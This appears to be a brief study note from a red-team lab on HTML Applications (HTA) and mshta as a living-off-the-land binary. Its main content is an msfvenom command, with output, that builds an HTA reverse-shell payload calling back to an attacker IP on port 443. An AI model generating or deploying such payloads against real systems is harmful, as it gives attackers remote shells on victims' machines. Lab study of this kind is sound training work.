  

# HTA stands for “HTML Application.

  

- It allows you to create a downloadable file that takes all the information regarding how it is displayed and rendered. HTML Applications, also known as HTAs, which are dynamic HTML pages containing JScript and VBScript
- The LOLBINS (Living-of-the-land Binaries) tool mshta is used to execute HTA files. It can be executed by itself or automatically from Internet Explorer.

  

  

## **HTA Reverse Connection**

```Bash
user@machine$ msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.8.232.37 LPORT=443 -f hta-psh -o thm.hta
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of hta-psh file: 7692 bytes
Saved as: thm.hta
```